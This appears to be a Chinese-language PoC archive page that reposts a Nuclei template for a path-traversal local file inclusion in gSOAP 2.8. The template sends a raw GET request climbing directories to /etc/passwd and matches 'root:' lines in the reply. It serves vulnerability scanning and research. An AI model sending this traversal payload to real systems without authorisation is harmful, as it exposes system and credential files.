---
title: 'gsoap-lfi: gSOAP 2.8 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: gSOAP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/gsoap-lfi.yaml
biupoc_url: https://poc.biu.life/ti/z0JXatHUdn0VEFEWe9md3HC4Yhak797iGRmIsO24anu4mtyXPkcgmhWsTM-Lh-v8E3tXaZwOdKJYEIkTE-MCH8Thpw
references:
- https://www.exploit-db.com/exploits/47653
- https://nvd.nist.gov/vuln/detail/CVE-2019-25355
- https://www.sentinelone.com/vulnerability-database/cve-2019-25355/
- https://www.vulncheck.com/advisories/genivia-gsoap-gsoap-path-traversal
- https://github.com/advisories/GHSA-vh22-vqgf-cr4h
- https://www.genivia.com/advisory.html
---

# gsoap-lfi: gSOAP 2.8 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/z0JXatHUdn0VEFEWe9md3HC4Yhak797iGRmIsO24anu4mtyXPkcgmhWsTM-Lh-v8E3tXaZwOdKJYEIkTE-MCH8Thpw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：gSOAP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

gSOAP 2.8 is vulnerable to local file inclusion.

## PoC

```yaml
id: gsoap-lfi

info:
  name: gSOAP 2.8 - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: gSOAP 2.8 is vulnerable to local file inclusion.
  reference:
    - https://www.exploit-db.com/exploits/47653
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: edb,gsoap,lfi,vuln

http:
  - raw:
      - |
        GET /../../../../../../../../../etc/passwd HTTP/1.1
        Host: {{Hostname}}
        Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3
        Accept-Language: tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7
        Connection: close

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:[x*]:0:0"

      - type: status
        status:
          - 200
# digest: 4b0a004830460221009881b53c5873dea0997434fffa996b02191cc560cf13bd331571cd5393928d27022100cb08de45e1e6de5dcf1c83c988a412d56a899c4d4578073e848a234b6f7e74d3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_gsoap-lfi-gsoap-2-8-local-file-inclusion.yaml`](../../pocs/2025/2025_gsoap-lfi-gsoap-2-8-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/gsoap-lfi.yaml
- https://www.exploit-db.com/exploits/47653
- https://nvd.nist.gov/vuln/detail/CVE-2019-25355
- https://www.sentinelone.com/vulnerability-database/cve-2019-25355/
- https://www.vulncheck.com/advisories/genivia-gsoap-gsoap-path-traversal
- https://github.com/advisories/GHSA-vh22-vqgf-cr4h
- https://www.genivia.com/advisory.html
